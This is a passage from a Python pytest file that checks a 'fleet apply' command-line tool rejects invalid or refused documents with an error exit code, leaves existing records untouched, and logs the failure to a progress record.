    monkeypatch.setattr("sys.argv", ["fleet", "apply", "--plan", "--source", source])

    assert fleet_mod.main() == fleet_mod.INVALID_DOCUMENT_EXIT
    if existing is None:
        assert not record.exists()
    else:
        assert record.read_text() == existing


def test_a_refused_apply_still_records_its_failure(tmp_path, monkeypatch):
    from local import fleet as fleet_mod
    from local import progress

    monkeypatch.setenv("LOCAL_FLEET_PATH", _stage_refused_document(tmp_path, monkeypatch))
    cfg.get_settings.cache_clear()
    monkeypatch.setattr("sys.argv", ["fleet", "apply"])

    assert fleet_mod.main() == fleet_mod.INVALID_DOCUMENT_EXIT
    assert progress.read()["error"].startswith("fleet apply failed: ")
